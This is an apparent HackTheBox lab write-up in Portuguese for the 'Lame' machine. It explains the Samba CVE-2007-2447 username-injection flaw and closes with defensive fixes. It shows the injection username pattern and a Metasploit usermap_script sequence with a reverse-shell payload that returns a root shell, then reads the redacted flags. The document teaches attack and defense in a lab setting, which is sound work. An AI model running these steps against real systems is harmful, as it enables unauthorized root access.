# HackTheBox — Lame

**Dificuldade:** Easy · **OS:** Linux · **Categoria:** smb · metasploit · CVE-2007-2447

Primeira máquina "de verdade" (fora do Starting Point): um **root direto** explorando uma
falha clássica do Samba. Resolvida **100% por CLI** (sem GUI/VNC), dirigindo uma VM Kali.

## Recon

```
$ nmap -sT -Pn -p139,445 <target>
PORT    STATE SERVICE
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds
```

As portas **139/445 (SMB)** estão abertas. A enumeração de versão (`nmap -sV`, `smbclient`)
identifica **Samba 3.0.20** — uma versão com vulnerabilidade conhecida.

## A vulnerabilidade — CVE-2007-2447 (Samba "username map script")

Quando o Samba 3.0.20–3.0.25rc3 está configurado com a opção `username map script`, ele
passa o **nome de usuário** fornecido na autenticação para um shell **sem sanitização**.
Um nome como `` /=`nohup <comando>` `` faz o Samba **executar o comando** — e como o `smbd`
roda como **root**, o comando roda como root. É *command injection* na própria tela de login,
antes mesmo de autenticar.

## Exploração

Módulo pronto do Metasploit (`exploit/multi/samba/usermap_script`) com um *reverse shell*:

```
msf6 > use exploit/multi/samba/usermap_script
msf6 > set RHOSTS <target>
msf6 > set LHOST <vpn-ip>
msf6 > set payload cmd/unix/reverse
msf6 > exploit -z
[*] Command shell session 1 opened (<vpn-ip>:4444 -> <target>:xxxxx)
```

Solução completa em [`lame.rc`](lame.rc) (resource file — roda tudo de uma vez).

O shell já vem como **root**, então as duas flags saem na mesma sessão:

```
$ id
uid=0(root) gid=0(root)
$ hostname
lame
$ cat /home/makis/user.txt
********************************   (32 hex — redigida)
$ cat /root/root.txt
********************************   (32 hex — redigida)
```

## Correção (defesa)

- **Atualizar o Samba** — a falha foi corrigida no 3.0.25. Nunca rodar versões de 2007.
- **Não usar `username map script`** com entrada não confiável; se precisar de mapeamento,
  usar arquivo estático (`username map = /etc/samba/smbusers`), não um script.
- **Mínimo privilégio**: isolar o serviço, não deixar o `smbd` com mais poder que o necessário.
- Expor SMB só na rede interna, **nunca** na internet.

A lição aqui é diferente da Meow/Fawn: não foi senha padrão nem serviço aberto — foi um
**bug de injeção de comando** num software desatualizado. Defesa nº 1: **manter tudo
atualizado** (patch management).
